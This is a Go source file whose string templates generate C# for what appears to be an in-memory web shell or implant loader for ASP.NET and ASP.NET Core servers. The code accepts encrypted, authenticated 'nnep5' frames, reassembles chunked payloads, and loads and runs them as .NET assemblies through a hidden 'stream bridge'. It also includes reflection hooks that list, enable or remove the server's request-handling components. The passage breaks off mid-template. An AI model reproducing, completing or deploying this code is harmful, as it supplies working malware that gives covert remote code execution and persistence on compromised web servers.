package hooks

import (
	"fmt"
	"strings"
)

const dotnetBootstrapTemplate = `const int StageHead = 56;
const int RawMax = 262144;
//@@NN_REQ_BEGIN
const int FrameRawMax = 524288;
//@@NN_END
const int PartMax = 64;
//@@NN_REQ_BEGIN
const int FramePartMax = 300;
//@@NN_END
const int ActiveMax = 4;
const int RuntimeFlags = %RUNTIME_FLAGS%;
private sealed class Frame {
public int Mode, Flags, Suite;
public byte[] Worker, Nonce, Trace, Text;
}
private sealed class Transfer {
public byte[] Digest;
public byte[][] Parts;
//@@NN_RESP_BEGIN
public byte[] Response;
//@@NN_END
public int Size;
public bool Gzip;
public DateTime Touched;
}
static readonly object Sync = new object();
static readonly Dictionary<string, Transfer> Transfers = new Dictionary<string, Transfer>(StringComparer.Ordinal);
static readonly byte[][] Seen = new byte[256][];
static int SeenAt;
static byte[] Psk, Site, Root, Magic, CipherIn, MacIn, CipherOut, MacOut, BootID;
static volatile object Connector;
static byte[] ConnectorDigest;
%CONNECTOR_CONTEXT%
static int Now() {
return (int)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
}
static byte[] Mac(byte[] key, byte[] data) { return Mac(key, data, 0, data.Length); }
static byte[] Mac(byte[] key, byte[] data, int offset, int length) {
using (HMACSHA256 hmac = new HMACSHA256(key)) return hmac.ComputeHash(data, offset, length);
}
static byte[] Mac2(byte[] key, byte[] aad, byte[] data, int offset, int length) {
using (HMACSHA256 hmac = new HMACSHA256(key)) {
hmac.TransformBlock(aad, 0, aad.Length, null, 0);
hmac.TransformFinalBlock(data, offset, length);
return hmac.Hash;
}
}
static byte[] BuildAad(int dir, int suite, int ctLen, byte[] outer) {
byte[] aad = new byte[19];
aad[0] = 0x50;
aad[1] = (byte)dir;
aad[2] = (byte)suite;
PutBE(aad, 3, ctLen);
Copy(outer, 0, aad, 7, 12);
return aad;
}
static byte[] Hash(byte[] data) {
using (SHA256 sha = SHA256.Create()) return sha.ComputeHash(data);
}
static void FillRandom(byte[] data) {
RandomNumberGenerator random = RandomNumberGenerator.Create();
try { random.GetBytes(data); }
finally {
IDisposable disposable = random as IDisposable;
if (disposable != null) disposable.Dispose();
}
}
static bool Equal(byte[] left, byte[] right) {
if (left == null || right == null || left.Length != right.Length) return false;
int delta = 0;
for (int index = 0; index < left.Length; index++) delta |= left[index] ^ right[index];
return delta == 0;
}
static bool Match(byte[] source, int offset, byte[] expected) {
return Equal(Slice(source, offset, expected.Length), expected);
}
static int ReadBE(byte[] data, int offset) {
return (data[offset] << 24) | (data[offset + 1] << 16) | (data[offset + 2] << 8) | data[offset + 3];
}
static void PutBE(byte[] data, int offset, int value) {
data[offset] = (byte)(value >> 24);
data[offset + 1] = (byte)(value >> 16);
data[offset + 2] = (byte)(value >> 8);
data[offset + 3] = (byte)value;
}
%CRYPTO_HELPERS%
static void Init() {
if (Root != null) return;
lock (Sync) {
if (Root != null) return;
Psk = DecodeHex(Secret);
Site = DecodeHex(SiteID);
if (Psk == null || Psk.Length != 32 || Site == null || Site.Length != 12) throw new InvalidOperationException("invalid bootstrap identity");
Root = Mac(Site, Psk);
Magic = Slice(Mac(Root, Bytes("nnep5/magic\u0001")), 0, 2);
CipherIn = Slice(Mac(Root, Bytes("nnep5/c2e/enc\u0001")), 0, 16);
MacIn = Mac(Root, Bytes("nnep5/c2e/mac\u0001"));
CipherOut = Slice(Mac(Root, Bytes("nnep5/e2c/enc\u0001")), 0, 16);
MacOut = Mac(Root, Bytes("nnep5/e2c/mac\u0001"));
BootID = new byte[8];
FillRandom(BootID);
}
}
static bool Fresh(byte[] nonce) {
lock (Sync) {
for (int index = 0; index < Seen.Length; index++) if (Equal(Seen[index], nonce)) return false;
Seen[SeenAt] = Slice(nonce, 0, nonce.Length);
SeenAt = (SeenAt + 1) & 255;
return true;
}
}
static Frame Open(byte[] wire, bool resp) {
if (wire == null || wire.Length < FrameMin || wire.Length > 1048652) return null;
Init();
int ctLen = wire.Length - 28;
byte[] outer = Slice(wire, 0, 12);
int matched;
byte[] inner = DecryptPayload(resp, outer, wire, ctLen, out matched);
if (inner == null || inner.Length < 48 || !Match(inner, 0, Magic)) return null;
int ver = inner[2] >> 4, mode = inner[2] & 15, flags = inner[3], suite = inner[4];
if (ver != 5 || mode > 8 || suite != matched || ((flags & 1) != 0) != resp || !Match(inner, 8, Site)) return null;
int length = (inner[5] << 16) | (inner[6] << 8) | inner[7];
if (length < 0 || length > 1048576 || length != inner.Length - 48) return null;
byte[] nonce = Slice(inner, 24, 12);
if (!resp) {
long skew = (long)Now() - (ReadBE(inner, 24) & 0xffffffffL);
if (skew < -120 || skew > 120 || !Fresh(nonce)) return null;
}
Frame frame = new Frame();
frame.Mode = mode;
frame.Flags = flags;
frame.Suite = suite;
frame.Worker = Slice(inner, 20, 4);
frame.Nonce = nonce;
frame.Trace = Slice(inner, 36, 12);
frame.Text = Slice(inner, 48, length);
return frame;
}
static byte[] Seal(Frame request, int mode, int flags, byte[] plain) {
byte[] outer = new byte[12], nonce = new byte[12], inner = new byte[48 + plain.Length], output = new byte[76 + plain.Length];
FillRandom(outer);
FillRandom(nonce);
PutBE(nonce, 0, Now());
inner[0] = Magic[0];
inner[1] = Magic[1];
inner[2] = (byte)(0x50 | mode);
inner[3] = (byte)(flags | 1);
inner[4] = (byte)request.Suite;
inner[5] = (byte)(plain.Length >> 16);
inner[6] = (byte)(plain.Length >> 8);
inner[7] = (byte)plain.Length;
Copy(Site, 0, inner, 8, 12);
Copy(request.Worker, 0, inner, 20, 4);
Copy(nonce, 0, inner, 24, 12);
Copy(request.Trace, 0, inner, 36, 12);
Copy(plain, 0, inner, 48, plain.Length);
EncryptPayload(request.Suite, outer, inner, output);
return output;
}
static byte[] Error(Frame request, string code) {
byte[] msg = Bytes(code), plain = new byte[6 + msg.Length];
PutBE(plain, 0, 0x4e4e4253);
plain[4] = 5;
plain[5] = 255;
Copy(msg, 0, plain, 6, msg.Length);
return Seal(request, 0, 0x31, plain);
}
static byte[] Ack(Frame request, byte[] plain) { return Seal(request, 0, 0x21, plain); }
static byte[] Challenge(Frame request) {
byte[] plain = new byte[24];
PutBE(plain, 0, 0x4e4e4253);
plain[4] = 5;
plain[5] = 2;
plain[6] = 5;
PutBE(plain, 8, RuntimeFlags);
PutBE(plain, 12, RawMax);
Copy(BootID, 0, plain, 16, 8);
return Seal(request, request.Mode, 0x31, plain);
}
static byte[] Unpack(byte[] payload, bool gzip, byte[] digest) {
byte[] raw = payload;
if (gzip) {
using (GZipStream input = new GZipStream(new MemoryStream(payload, false), CompressionMode.Decompress))
using (MemoryStream output = new MemoryStream()) {
byte[] buffer = new byte[8192];
int count;
while ((count = input.Read(buffer, 0, buffer.Length)) > 0) {
if (output.Length + count > RawMax) return null;
output.Write(buffer, 0, count);
}
raw = output.ToArray();
}
}
return raw.Length > 0 && raw.Length <= RawMax && Equal(Hash(raw), digest) ? raw : null;
}
static object Create(byte[] raw, bool inline, out object context) {
%CREATE_CONNECTOR%
}
static byte[] Invoke(object connector, byte[] wire) {
byte[][] holder = new byte[1][];
return connector.Equals(new object[]{wire, holder, Now()}) ? holder[0] : null;
}
static byte[] Inline(Frame request, byte[] payload, int bundleLength, bool gzip, byte[] digest) {
if (payload.Length < 4 + FrameMin) return Error(request, "chunk_invalid");
int length = ReadBE(payload, 0);
if (length != bundleLength || length < 1 || length > payload.Length - 4 - FrameMin) return Error(request, "chunk_invalid");
int businessLength = payload.Length - 4 - length;
if (businessLength > 76 + 1048576) return Error(request, "chunk_invalid");
lock (Sync) {
object created = null, inlineCtx = null;
try {
byte[] raw = Unpack(Slice(payload, 4, length), gzip, digest);
if (raw == null) return Error(request, "digest_mismatch");
created = Create(raw, true, out inlineCtx);
byte[] response = Invoke(created, Slice(payload, 4 + length, businessLength));
return response ?? Error(request, "load_failed");
}
catch { return Error(request, "load_failed"); }
finally {
if (created != null) try { created.Equals(new object[]{"shutdown"}); } catch { }
%RELEASE_CONNECTOR%
}
}
}
static byte[] StageChunk(Frame request, byte[] id, byte[] digest, int index, int count, int size, bool gzip, byte[] payload) {
lock (Sync) {
if (Connector != null && Equal(ConnectorDigest, digest)) return Ack(request, new byte[]{78, 78, 66, 83, 5, 1, 0, 0});
DateTime now = DateTime.UtcNow;
List<string> expired = new List<string>();
foreach (KeyValuePair<string, Transfer> entry in Transfers) {
if ((now - entry.Value.Touched).TotalSeconds > 60) expired.Add(entry.Key);
}
for (int item = 0; item < expired.Count; item++) Transfers.Remove(expired[item]);
string key = Convert.ToBase64String(id);
Transfer transfer;
if (!Transfers.TryGetValue(key, out transfer)) {
if (Transfers.Count >= ActiveMax) return Error(request, "chunk_invalid");
transfer = new Transfer();
transfer.Digest = Slice(digest, 0, 32);
transfer.Parts = new byte[count][];
transfer.Size = size;
transfer.Gzip = gzip;
transfer.Touched = now;
Transfers.Add(key, transfer);
}
if (!Equal(transfer.Digest, digest) || transfer.Parts.Length != count || transfer.Size != size || transfer.Gzip != gzip || transfer.Parts[index] != null) {
Transfers.Remove(key);
return Error(request, "chunk_invalid");
}
transfer.Parts[index] = payload;
transfer.Touched = now;
for (int next = 0; next < count; next++) {
if (transfer.Parts[next] != null) continue;
byte[] pending = new byte[]{78, 78, 66, 83, 5, 0, 0, 0};
pending[6] = (byte)(next >> 8);
pending[7] = (byte)next;
return Ack(request, pending);
}
Transfers.Remove(key);
try {
using (MemoryStream input = new MemoryStream(size)) {
int total = 0;
for (int part = 0; part < count; part++) {
input.Write(transfer.Parts[part], 0, transfer.Parts[part].Length);
total += transfer.Parts[part].Length;
}
if (total != size) return Error(request, "chunk_invalid");
byte[] raw = Unpack(input.ToArray(), gzip, digest);
if (raw == null) return Error(request, "digest_mismatch");
object nextCtx;
object created = Create(raw, false, out nextCtx);
%STORE_CONNECTOR%
return Ack(request, new byte[]{78, 78, 66, 83, 5, 1, 0, 0});
}
}
catch { return Error(request, "load_failed"); }
}
}
//@@NN_RESP_BEGIN
static byte[] StashResp(byte[] outWire) {
Frame synthetic = Open(outWire, true);
if (synthetic == null || (synthetic.Flags & 0x20) != 0) return null;
byte[] id = new byte[8];
FillRandom(id);
string key = "r:" + Convert.ToBase64String(id);
lock (Sync) {
DateTime now = DateTime.UtcNow;
List<string> expired = new List<string>();
string oldestKey = null;
DateTime oldestTime = DateTime.MaxValue;
foreach (KeyValuePair<string, Transfer> entry in Transfers) {
if ((now - entry.Value.Touched).TotalSeconds > 60) expired.Add(entry.Key);
else if (entry.Value.Touched < oldestTime) { oldestTime = entry.Value.Touched; oldestKey = entry.Key; }
}
for (int item = 0; item < expired.Count; item++) Transfers.Remove(expired[item]);
if (Transfers.Count >= ActiveMax && oldestKey != null) Transfers.Remove(oldestKey);
Transfer t = new Transfer();
t.Response = outWire;
t.Touched = now;
Transfers[key] = t;
}
int sliceLen = Math.Min(1800, outWire.Length);
byte[] plain = new byte[22 + sliceLen];
PutBE(plain, 0, 0x4e4e4253);
plain[4] = 5;
plain[5] = 4;
Copy(id, 0, plain, 6, 8);
PutBE(plain, 14, outWire.Length);
PutBE(plain, 18, 0);
Copy(outWire, 0, plain, 22, sliceLen);
synthetic.Mode = 0;
return Ack(synthetic, plain);
}
static byte[] PullResp(Frame request, byte[] plain) {
if (Connector == null) return Challenge(request);
if (plain.Length != 18) return Error(request, "chunk_invalid");
byte[] id = Slice(plain, 6, 8);
int offset = ReadBE(plain, 14);
string key = "r:" + Convert.ToBase64String(id);
byte[] stored = null;
int end = 0;
lock (Sync) {
DateTime now = DateTime.UtcNow;
List<string> expired = new List<string>();
foreach (KeyValuePair<string, Transfer> entry in Transfers) {
if ((now - entry.Value.Touched).TotalSeconds > 60) expired.Add(entry.Key);
}
for (int item = 0; item < expired.Count; item++) Transfers.Remove(expired[item]);
Transfer tr;
if (!Transfers.TryGetValue(key, out tr) || tr.Response == null || offset < 0 || offset >= tr.Response.Length) return Error(request, "chunk_invalid");
stored = tr.Response;
end = Math.Min(offset + 1800, stored.Length);
tr.Touched = now;
if (end >= stored.Length) Transfers.Remove(key);
}
int sliceLen = end - offset;
byte[] outPlain = new byte[22 + sliceLen];
PutBE(outPlain, 0, 0x4e4e4253);
outPlain[4] = 5;
outPlain[5] = 4;
Copy(id, 0, outPlain, 6, 8);
PutBE(outPlain, 14, stored.Length);
PutBE(outPlain, 18, offset);
Copy(stored, offset, outPlain, 22, sliceLen);
return Ack(request, outPlain);
}
//@@NN_END
//@@NN_REQ_BEGIN
static byte[] StageFrameChunk(Frame request, byte[] id, byte[] digest, int index, int count, int size, byte[] payload) {
object active = Connector;
if (active == null) return Challenge(request);
byte[] assembled = null;
lock (Sync) {
DateTime now = DateTime.UtcNow;
List<string> expired = new List<string>();
foreach (KeyValuePair<string, Transfer> entry in Transfers) {
if ((now - entry.Value.Touched).TotalSeconds > 60) expired.Add(entry.Key);
}
for (int item = 0; item < expired.Count; item++) Transfers.Remove(expired[item]);
string key = "f:" + Convert.ToBase64String(id);
Transfer transfer;
if (!Transfers.TryGetValue(key, out transfer)) {
if (index != 0 || Transfers.Count >= ActiveMax) return Error(request, "chunk_invalid");
transfer = new Transfer();
transfer.Digest = Slice(digest, 0, 32);
transfer.Parts = new byte[count][];
transfer.Size = size;
transfer.Touched = now;
Transfers.Add(key, transfer);
}
if (!Equal(transfer.Digest, digest) || transfer.Parts.Length != count || transfer.Size != size || transfer.Parts[index] != null) {
Transfers.Remove(key);
return Error(request, "chunk_invalid");
}
transfer.Parts[index] = payload;
transfer.Touched = now;
for (int next = 0; next < count; next++) {
if (transfer.Parts[next] != null) continue;
byte[] pending = new byte[]{78, 78, 66, 83, 5, 0, 0, 0};
pending[6] = (byte)(next >> 8);
pending[7] = (byte)next;
return Ack(request, pending);
}
Transfers.Remove(key);
using (MemoryStream input = new MemoryStream(size)) {
int total = 0;
for (int part = 0; part < count; part++) {
input.Write(transfer.Parts[part], 0, transfer.Parts[part].Length);
total += transfer.Parts[part].Length;
}
if (total != size) return Error(request, "chunk_invalid");
assembled = input.ToArray();
}
}
if (!Equal(Hash(assembled), digest)) return Error(request, "digest_mismatch");
byte[] response = Invoke(active, assembled);
return response ?? Error(request, "exec_failed");
}
//@@NN_END
static byte[] ProcessFrame(byte[] wire) {
if (wire == null || wire.Length < FrameMin) return null;
object active = Connector;
if (active != null) {
byte[] res = Invoke(active, wire);
if (res != null) return res;
}
Frame request = Open(wire, false);
if (request == null) return null;
if ((request.Flags & 0x20) == 0) return (active != null || (request.Flags & 0x40) != 0) ? null : Challenge(request);
if ((request.Flags & 0x21) != 0x20 || request.Mode != 0) return null;
byte[] plain = request.Text;
//@@NN_RESP_BEGIN
if (plain.Length >= 6 && ReadBE(plain, 0) == 0x4e4e4253 && plain[4] == 5 && plain[5] == 4) return PullResp(request, plain);
//@@NN_END
if (plain.Length <= StageHead || ReadBE(plain, 0) != 0x4e4e4253 || plain[4] != 5) return Error(request, "chunk_invalid");
int operation = plain[5], gzip = plain[6], metadata = plain[7];
int index = (plain[16] << 8) | plain[17], count = (plain[18] << 8) | plain[19], size = ReadBE(plain, 20);
//@@NN_REQ_BEGIN
if (operation == 3) {
if (gzip != 0 || metadata != 0 || index >= count || count < 1 || count > FramePartMax || size < FrameMin || size > FrameRawMax) return Error(request, "chunk_invalid");
byte[] fPayload = Slice(plain, StageHead, plain.Length - StageHead);
if (fPayload.Length > size) return Error(request, "chunk_invalid");
return StageFrameChunk(request, Slice(plain, 8, 8), Slice(plain, 24, 32), index, count, size, fPayload);
}
//@@NN_END
if ((operation != 1 && operation != 2) || gzip > 1 || metadata != 0 || index >= count || (operation == 2 && index != 0) || count < 1 || count > PartMax || size < 1 || size > RawMax) {
return Error(request, "chunk_invalid");
}
byte[] digest = Slice(plain, 24, 32), payload = Slice(plain, StageHead, plain.Length - StageHead);
if (payload.Length > size && operation == 1) return Error(request, "chunk_invalid");
if (operation == 2) return count == 1 ? Inline(request, payload, size, gzip == 1, digest) : Error(request, "chunk_invalid");
return StageChunk(request, Slice(plain, 8, 8), digest, index, count, size, gzip == 1, payload);
}
`

const dotnetCryptoLegacy = `static byte[] AesCtrXor(byte[] key, byte[] nonce, byte[] src, int offset, int length) {
if (length <= 0) return new byte[0];
int blocks = (length + 15) >> 4, padded = blocks << 4;
byte[] ctr = new byte[padded], ks = new byte[padded], dst = new byte[length];
uint counter = 1;
for (int b = 0, p = 0; b < blocks; b++, p += 16, counter++) {
Copy(nonce, 0, ctr, p, 12);
PutBE(ctr, p + 12, unchecked((int)counter));
}
SymmetricAlgorithm alg = null;
try {
alg = CryptoConfig.CreateFromName("System.Security.Cryptography.AesCryptoServiceProvider") as SymmetricAlgorithm;
if (alg == null) { Type t = Type.GetType("System.Security.Cryptography.AesCryptoServiceProvider, System.Core, Version=3.5.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"); if (t != null) alg = Activator.CreateInstance(t) as SymmetricAlgorithm; }
} catch { }
if (alg == null) alg = new RijndaelManaged();
using (alg) {
alg.KeySize = 128; alg.BlockSize = 128; alg.Mode = CipherMode.ECB; alg.Padding = PaddingMode.None; alg.Key = key;
using (ICryptoTransform enc = alg.CreateEncryptor()) {
int done = 0;
while (done < padded) { int n = enc.TransformBlock(ctr, done, padded - done, ks, done); if (n <= 0) throw new CryptographicException("ecb"); done += n; }
}
}
for (int i = 0; i < length; i++) dst[i] = (byte)(src[offset + i] ^ ks[i]);
return dst;
}
static byte[] DecryptPayload(bool resp, byte[] outer, byte[] wire, int ctLen, out int matched) {
matched = 0;
byte[] ek = resp ? CipherOut : CipherIn, mk = resp ? MacOut : MacIn;
byte[] aad = BuildAad(resp ? 1 : 0, 2, ctLen, outer);
if (!Equal(Slice(Mac2(mk, aad, wire, 12, ctLen), 0, 16), Slice(wire, 12 + ctLen, 16))) return null;
matched = 2;
return AesCtrXor(ek, outer, wire, 12, ctLen);
}
static void EncryptPayload(int suite, byte[] outer, byte[] inner, byte[] output) {
Copy(outer, 0, output, 0, 12);
byte[] aad = BuildAad(1, 2, inner.Length, outer);
byte[] enc = AesCtrXor(CipherOut, outer, inner, 0, inner.Length);
Copy(enc, 0, output, 12, enc.Length);
Copy(Mac2(MacOut, aad, enc, 0, enc.Length), 0, output, 12 + enc.Length, 16);
}`

const dotnetCryptoModern = `static byte[] AesCtrXor(byte[] key, byte[] nonce, byte[] src, int offset, int length) {
if (length <= 0) return new byte[0];
int blocks = (length + 15) >> 4, padded = blocks << 4;
byte[] ctr = new byte[padded], ks = new byte[padded], dst = new byte[length];
uint counter = 1;
for (int b = 0, p = 0; b < blocks; b++, p += 16, counter++) {
Copy(nonce, 0, ctr, p, 12);
PutBE(ctr, p + 12, unchecked((int)counter));
}
using (Aes alg = Aes.Create()) {
alg.KeySize = 128; alg.BlockSize = 128; alg.Mode = CipherMode.ECB; alg.Padding = PaddingMode.None; alg.Key = key;
using (ICryptoTransform enc = alg.CreateEncryptor()) {
int done = 0;
while (done < padded) { int n = enc.TransformBlock(ctr, done, padded - done, ks, done); if (n <= 0) throw new CryptographicException("ecb"); done += n; }
}
}
for (int i = 0; i < length; i++) dst[i] = (byte)(src[offset + i] ^ ks[i]);
return dst;
}
static byte[] DecryptPayload(bool resp, byte[] outer, byte[] wire, int ctLen, out int matched) {
matched = 0;
byte[] ek = resp ? CipherOut : CipherIn, mk = resp ? MacOut : MacIn;
int dir = resp ? 1 : 0;
byte[] aad1 = BuildAad(dir, 1, ctLen, outer);
try {
byte[] inner = new byte[ctLen];
#if NET8_0_OR_GREATER
using (var gcm = new AesGcm(ek, 16))
#else
using (var gcm = new AesGcm(ek))
#endif
gcm.Decrypt(wire.AsSpan(0, 12), wire.AsSpan(12, ctLen), wire.AsSpan(12 + ctLen, 16), inner.AsSpan(), aad1.AsSpan());
matched = 1;
return inner;
}
catch { }
byte[] aad2 = BuildAad(dir, 2, ctLen, outer);
if (!Equal(Slice(Mac2(mk, aad2, wire, 12, ctLen), 0, 16), Slice(wire, 12 + ctLen, 16))) return null;
matched = 2;
return AesCtrXor(ek, outer, wire, 12, ctLen);
}
static void EncryptPayload(int suite, byte[] outer, byte[] inner, byte[] output) {
Copy(outer, 0, output, 0, 12);
byte[] aad = BuildAad(1, suite, inner.Length, outer);
if (suite == 1) {
#if NET8_0_OR_GREATER
using (var gcm = new AesGcm(CipherOut, 16))
#else
using (var gcm = new AesGcm(CipherOut))
#endif
gcm.Encrypt(output.AsSpan(0, 12), inner.AsSpan(), output.AsSpan(12, inner.Length), output.AsSpan(12 + inner.Length, 16), aad.AsSpan());
return;
}
byte[] enc = AesCtrXor(CipherOut, outer, inner, 0, inner.Length);
Copy(enc, 0, output, 12, enc.Length);
Copy(Mac2(MacOut, aad, enc, 0, enc.Length), 0, output, 12 + enc.Length, 16);
}`

func dotnetBootstrapTemplateFor(runtimeFlags int, modern bool, connectorContext, createConnector, storeConnector, releaseConnector string, needReqChunk, needRespPull bool) string {
	cryptoHelpers := dotnetCryptoLegacy
	if modern {
		cryptoHelpers = dotnetCryptoModern
	}
	replacements := strings.NewReplacer(
		"%RUNTIME_FLAGS%", fmt.Sprintf("%d", runtimeFlags),
		"%CRYPTO_HELPERS%", cryptoHelpers,
		"%CONNECTOR_CONTEXT%", connectorContext,
		"%CREATE_CONNECTOR%", createConnector,
		"%STORE_CONNECTOR%", storeConnector,
		"%RELEASE_CONNECTOR%", releaseConnector,
	)
	return replacements.Replace(renderBootstrapTemplate(dotnetBootstrapTemplate, needReqChunk, needRespPull))
}

const dotnetCoreHostTemplate = `internal static class StreamHost{
static readonly object ContainerSync=new object();
static readonly List<ContainerRegistration> ContainerRegistrations=new List<ContainerRegistration>();
internal static readonly AsyncLocal<HttpContext> CurrentContext=new AsyncLocal<HttpContext>();
static volatile IServiceProvider _lastServices;
internal static void CaptureServices(HttpContext context){
IServiceProvider services=context==null?null:context.RequestServices;
if(services==null)return;
PropertyInfo rootProp=services.GetType().GetProperty("RootProvider",BindingFlags.Instance|BindingFlags.Public|BindingFlags.NonPublic);
IServiceProvider root=rootProp==null?null:rootProp.GetValue(services,null)as IServiceProvider;
_lastServices=root??services;
}
internal sealed class ContainerRegistration{
public readonly object Component;public readonly bool ActiveEndpoint;internal bool Managed;public readonly string SiteBaseID;
public ContainerRegistration(object component,bool activeEndpoint,bool managed,string siteBaseID){Component=component;ActiveEndpoint=activeEndpoint;Managed=managed;SiteBaseID=siteBaseID??"";}
}
internal static void RegisterContainerComponent(object component,string siteBaseID){RegisterContainerComponent(component,siteBaseID,false);}
internal static void RegisterManagedContainerComponent(object component,string siteBaseID){RegisterContainerComponent(component,siteBaseID,true);}
static void RegisterContainerComponent(object component,string siteBaseID,bool managed){
if(component==null)return;
string normalizedSiteBaseID=(siteBaseID??"").ToLowerInvariant();
lock (ContainerSync){
for(int i=0;i<ContainerRegistrations.Count;i++){
if(!object.ReferenceEquals(ContainerRegistrations[i].Component,component))continue;
if(managed)ContainerRegistrations[i].Managed=true;
return;
}
ContainerRegistrations.Add(new ContainerRegistration(component,false,managed,normalizedSiteBaseID));
}
}
internal static object[] ContainerRegistrationSnapshot(){
return ContainerRegistrationSnapshot(null);
}
static object[] ContainerRegistrationSnapshot(HostHook requester){
object activeConnector=Connector;
string activeSiteBaseID=requester==null?"":requester.SiteBaseID;
bool requesterActive=requester!=null&&object.ReferenceEquals(requester.BoundConnector,activeConnector);
lock (ContainerSync){
object[]items=new object[ContainerRegistrations.Count];
for(int i=0;i<items.Length;i++){
ContainerRegistration current=ContainerRegistrations[i];
bool active=requesterActive&&current.Managed
&&string.Equals(current.SiteBaseID,activeSiteBaseID,StringComparison.OrdinalIgnoreCase);
items[i]=new ContainerRegistration(current.Component,active,current.Managed,current.SiteBaseID);
}
return items;
}
}
internal static bool ContainerSetEnabled(object component,bool enabled){
if(component==null)return false;
PropertyInfo property=component.GetType().GetProperty("Enabled",BindingFlags.Instance|BindingFlags.Public|BindingFlags.NonPublic);
if(property==null||!property.CanWrite||property.PropertyType!=typeof(bool))return false;
property.SetValue(component,enabled,null);return true;
}
internal static bool ContainerRemoveRegistration(object component){
if(component==null)return false;
lock (ContainerSync){
for(int i=0;i<ContainerRegistrations.Count;i++)if(object.ReferenceEquals(ContainerRegistrations[i].Component,component)){ContainerRegistrations.RemoveAt(i);return true;}
return false;
}
}
static readonly object BridgeLock=new object();static volatile object _streamBridge;static AssemblyLoadContext _bridgeContext;
internal static bool IsStream(HttpContext context){
object bridge=_streamBridge;return bridge!=null&&bridge.Equals(new object[]{"is_stream",context});
}
internal static async Task<bool>HandleStream(HttpContext context,Func<Task>next){
object bridge=_streamBridge;if (bridge==null)return false;var taskOut=new Task[1];if (!bridge.Equals(new object[]{"handle_async",context,next,taskOut})||taskOut[0]==null)return false;await taskOut[0];return true;
}
internal static async Task<bool>HandleDuplex(HttpContext c,byte[]w,byte[][]a){
object b=_streamBridge;if(b==null)return false;var t=new Task[1];if(!b.Equals(new object[]{"handle_duplex",w,c,DuplexFormat(),a,t})||t[0]==null)return false;await t[0];return true;
}
static bool InstallBridge(string className,byte[]payload,object connector){
lock (BridgeLock){
object previous=_streamBridge;AssemblyLoadContext previousContext=_bridgeContext;_streamBridge=null;_bridgeContext=null;
if(previous!=null)try{previous.Equals(new object[]{"shutdown"});}catch{}
previousContext?.Unload();
AssemblyLoadContext context=new AssemblyLoadContext("stream-bridge",isCollectible:true);
try {
using var input=new MemoryStream(payload,writable:false);Assembly assembly=context.LoadFromStream(input);object bridge=Activator.CreateInstance(assembly.GetType(string.IsNullOrEmpty(className)?"NoOneDotNetCoreStreamBridge":className,true));if (!bridge.Equals(new object[]{"init",connector}))throw new InvalidOperationException("stream bridge initialization failed");_bridgeContext=context;_streamBridge=bridge;return true;
}
catch {context.Unload();throw;}
}
}
internal static void Uninstall(){
lock (BridgeLock){
object bridge=_streamBridge;AssemblyLoadContext context=_bridgeContext;_streamBridge=null;_bridgeContext=null;if (bridge!=null)bridge.Equals(new object[]{"shutdown"});context?.Unload();
}
}
internal sealed class HostHook{
object boundConnector;string siteBaseID="";
internal object BoundConnector{get{return boundConnector;}}
internal string SiteBaseID{get{return siteBaseID;}}
internal void Bind(object connector,string value){boundConnector=connector;siteBaseID=value??"";}
public override bool Equals(object value){
if (!(value is object[]args)||args.Length==0)return false;
string action=args[0]as string;
if (action=="install_bridge"&&args.Length==4)return InstallBridge(args[1]as string,args[2]as byte[],args[3]);
if (action=="uninstall_bridge"){Uninstall();return true;}
if (action=="container_context"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];
if(outArgs.Length<2)return false;
HttpContext context=CurrentContext.Value;
IServiceProvider services=(context==null?null:context.RequestServices)??_lastServices;
outArgs[0]=context;outArgs[1]=services;return context!=null||services!=null;
}
if (action=="container_registrations"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];
if(outArgs.Length<1)return false;
outArgs[0]=ContainerRegistrationSnapshot(this);return true;
}
if (action=="container_host_kind"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];
if(outArgs.Length<2)return false;
outArgs[0]="aspnet_core";outArgs[1]=siteBaseID.Length==0?SiteID:siteBaseID;return true;
}
if (action=="container_enable"&&args.Length==3)return ContainerSetEnabled(args[1],args[2] is bool&&(bool)args[2]);
if (action=="container_remove_registration"&&args.Length==2)return ContainerRemoveRegistration(args[1]);
if (action=="container_endpoint_sources"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];
if(outArgs.Length<1)return false;
HttpContext context=CurrentContext.Value;
IServiceProvider services=(context==null?null:context.RequestServices)??_lastServices;
if(services==null)return false;
outArgs[0]=services.GetService(typeof(IEnumerable<EndpointDataSource>));return outArgs[0]!=null;
}
return false;
}
public override int GetHashCode(){return 0;}
}
}
`
const dotnetAshxNet45WsMethod = `static bool HandleWebSocket(HttpContext context){
object bridge=_streamBridge;
if (bridge==null)return false;
context.AcceptWebSocketRequest(delegate(AspNetWebSocketContext wsCtx){
object[]taskOut=new object[1];
if (bridge.Equals(new object[]{"handle_ws",wsCtx,taskOut})&&taskOut[0] is Task)return (Task)taskOut[0];
return Task.FromResult(0);
});
return true;
}
`

const dotnetAshxHostTemplate = `static volatile object _streamBridge;
static readonly object ContainerSync=new object();
static readonly List<ContainerRegistration> ContainerRegistrations=new List<ContainerRegistration>();
[ThreadStatic] static HttpContext _containerContext;
internal sealed class ContainerRegistration{
public readonly object Component;public readonly bool ActiveEndpoint;internal bool Managed;public readonly string SiteBaseID;
public ContainerRegistration(object component,bool activeEndpoint,bool managed,string siteBaseID){Component=component;ActiveEndpoint=activeEndpoint;Managed=managed;SiteBaseID=siteBaseID??"";}
}
public static void RegisterContainerComponent(object component){
RegisterContainerComponent(component,false);
}
public static void RegisterManagedContainerComponent(object component){
RegisterContainerComponent(component,true);
}
static void RegisterContainerComponent(object component,bool managed){
if(component==null)return;
string normalizedSiteBaseID=(SiteID??"").ToLowerInvariant();
lock (ContainerSync){
for(int i=0;i<ContainerRegistrations.Count;i++){
if(!object.ReferenceEquals(ContainerRegistrations[i].Component,component))continue;
if(managed)ContainerRegistrations[i].Managed=true;
return;
}
ContainerRegistrations.Add(new ContainerRegistration(component,false,managed,normalizedSiteBaseID));
}
}
internal static object[] ContainerRegistrationSnapshot(){
return ContainerRegistrationSnapshot(null);
}
static object[] ContainerRegistrationSnapshot(HostHook requester){
object activeConnector=Connector;
string activeSiteBaseID=requester==null?"":requester.SiteBaseID;
bool requesterActive=requester!=null&&object.ReferenceEquals(requester.BoundConnector,activeConnector);
lock (ContainerSync){
object[]items=new object[ContainerRegistrations.Count];
for(int i=0;i<items.Length;i++){
ContainerRegistration current=ContainerRegistrations[i];
bool active=requesterActive&&current.Managed
